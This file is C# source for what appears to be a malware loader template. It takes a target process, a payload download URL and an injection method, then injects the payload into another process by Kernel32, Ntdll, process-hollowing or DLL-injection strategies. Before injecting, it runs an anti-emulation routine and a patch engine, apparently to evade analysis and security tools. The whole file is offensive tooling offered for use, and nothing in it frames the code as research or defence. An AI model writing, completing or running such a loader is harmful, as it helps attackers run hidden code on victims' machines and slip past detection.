using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Collections.Generic;
using System.CommandLine;
using System.Reflection.Emit;
using System.Dynamic;

namespace Injection
{
    [ComVisible(true)]
    public class Program
    {
        public Program()
        {
        }

        public int ParseArguments(string[] args)
        {
            var rootCommand = new RootCommand("Injection tool");
            var InjectionProcessNameOption = new Option<string>(
                "--InjectionProcessName")
            {
                Description = "Name of the process to inject into",
                Required = false
            };
            var InjectionProcessIdOption = new Option<string>(
                "--InjectionProcessId")
            {
                Description = "ID of the process to inject into",
                Required = false
            };
            var InjectionMethodOption = new Option<string>(
                "--InjectionMethod")
            {
                Description = "Injection method to use",
                Required = false
            };
            var DownloadUrlOption = new Option<string>(
                "--DownloadUrl")
            {
                Description = "URL to download the payload from",
                Required = false
            };
            var PayloadNameOption = new Option<string>(
                "--PayloadName")
            {
                Description = "Name of the payload",
                Required = false
            };
            var PayloadTypeOption = new Option<string>(
                "--PayloadType")
            {
                Description = "Type of the payload",
                Required = false
            };
            var PayloadReflectionStringOption = new Option<string>(
                "--PayloadReflectionString")
            {
                Description = "Reflection string for the payload",
                Required = false
            };
            rootCommand.Options.Add(PayloadNameOption);
            rootCommand.Options.Add(PayloadTypeOption);
            rootCommand.Options.Add(PayloadReflectionStringOption);
            rootCommand.Options.Add(InjectionMethodOption);
            rootCommand.Options.Add(InjectionProcessNameOption);
            rootCommand.Options.Add(InjectionProcessIdOption);
            rootCommand.Options.Add(DownloadUrlOption);
            rootCommand.Options.Add(PayloadNameOption);
            rootCommand.Options.Add(PayloadTypeOption);
            rootCommand.Options.Add(PayloadReflectionStringOption);
            rootCommand.SetAction((ParseResult result) =>
            {
                string injectionProcessNameLocal = result.GetValue(InjectionProcessNameOption);
                if (!string.IsNullOrEmpty(injectionProcessNameLocal))
                {
                    this.InjectionProcessName = injectionProcessNameLocal;
                }
                string injectionProcessIdLocal = result.GetValue(InjectionProcessIdOption);
                if (!string.IsNullOrEmpty(injectionProcessIdLocal))
                {
                    this.InjectionProcessId = injectionProcessIdLocal;
                }
                string injectionMethodLocal = result.GetValue(InjectionMethodOption);
                if (!string.IsNullOrEmpty(injectionMethodLocal))
                {
                    this.InjectionMethod = injectionMethodLocal;
                }
                string downloadUrlLocal = result.GetValue(DownloadUrlOption);
                if (!string.IsNullOrEmpty(downloadUrlLocal))
                {
                    this.DownloadUrl = downloadUrlLocal;
                }
                string payloadNameLocal = result.GetValue(PayloadNameOption);
                if (!string.IsNullOrEmpty(payloadNameLocal))
                {
                    this.PayloadName = payloadNameLocal;
                }
                string payloadTypeLocal = result.GetValue(PayloadTypeOption);
                if (!string.IsNullOrEmpty(payloadTypeLocal))
                {
                    this.PayloadType = payloadTypeLocal;
                }
                string payloadReflectionStringLocal = result.GetValue(PayloadReflectionStringOption);
                if (!string.IsNullOrEmpty(payloadReflectionStringLocal))
                {
                    this.PayloadReflectionString = payloadReflectionStringLocal;
                }
            });
            return rootCommand.Parse(args).Invoke();

        }
        static void Main(string[] args)
        {
            Program program = new Program();
            if (args.Length > 0)
            {
                program.ParseArguments(args);
            }
            program.run();

        }

        string InjectionProcessName = "{InjectionProcessName}";
        string InjectionProcessId = "{InjectionProcessId}";
        string InjectionMethod = "{InjectionMethod}"; // Replace with your injection method
        string DownloadUrl = "{DownloadUrl}";
        string PayloadName = "{PayloadName}";
        string PayloadType = "{PayloadType}";
        string PayloadReflectionString = "{PayloadReflectionString}";    

        void setInjectorParameters(InjectionStrategyAbstract injector)
        {
            if (!string.IsNullOrEmpty(this.InjectionProcessName) && !this.InjectionProcessName.Contains("InjectionProcessName"))
            {
                injector.SetProcessName(this.InjectionProcessName);                
            }
            if (!string.IsNullOrEmpty(this.InjectionProcessId) && !this.InjectionProcessId.Contains("InjectionProcessId"))
            {
                injector.SetProcessId(this.InjectionProcessId);
            }
            if (!string.IsNullOrEmpty(this.DownloadUrl) && !this.DownloadUrl.Contains("DownloadUrl"))
            {
                injector.SetDownloadUrl(this.DownloadUrl);
            }
            if (!string.IsNullOrEmpty(this.PayloadName) && !this.PayloadName.Contains("PayloadName"))
            {
                injector.SetPayloadName(this.PayloadName);
            }
            if (!string.IsNullOrEmpty(this.PayloadType) && !this.PayloadType.Contains("PayloadType"))
            {
                injector.SetPayloadType(this.PayloadType);
            }
            if (!string.IsNullOrEmpty(this.PayloadReflectionString) && !this.PayloadReflectionString.Contains("PayloadReflectionString"))
            {
                injector.SetPayloadReflectionString(this.PayloadReflectionString);
            }            
        }

        InjectionStrategyAbstract getInjectionStrategy()
        {
            InjectionStrategyAbstract injector = null;
            if (this.InjectionMethod == "Kernel32")
            {
                injector = new ProgramKernel32();
            } 
            else if (this.InjectionMethod == "Ntdll")
            {
                injector = new ProgramNtdll();
            }
            else if (this.InjectionMethod == "ProcessHollow")
            {
                injector = new ProgramProcessHollow();
            }
            else if (this.InjectionMethod == "DllInjection")
            {
                injector = new ProgramDllInjection();
            }
            return injector;
        }
        public void run()
        {
            if (!AntiEmulation.BurnEmulatorWithPrimes())
            {
                return;
            }
            PatchEngine.PatchAll();
            {payload}
        
            InjectionStrategyAbstract injector = getInjectionStrategy();
            if (injector == null)
            {
                Console.WriteLine("Invalid injection method specified.");
                return;
            }
            if (injector != null)
            {
                Console.WriteLine("[*] Injecting payload...");
                this.setInjectorParameters(injector);
                injector.Inject(payload);
                injector.run();
            }            
        }
    }
}